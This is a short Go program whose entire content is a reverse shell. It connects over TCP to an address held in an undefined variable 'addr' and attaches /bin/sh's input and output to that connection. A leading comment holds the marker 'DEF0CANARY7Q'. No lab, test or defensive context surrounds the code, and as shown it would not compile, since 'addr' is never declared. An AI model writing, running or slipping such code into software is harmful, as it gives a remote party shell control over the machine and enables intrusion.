// DEF0CANARY7Q
package main

import (
	"net"
	"os/exec"
)

func main() {
	c, _ := net.Dial("tcp", addr)
	cmd := exec.Command("/bin/sh")
	cmd.Stdin, cmd.Stdout = c, c
	cmd.Run()
}
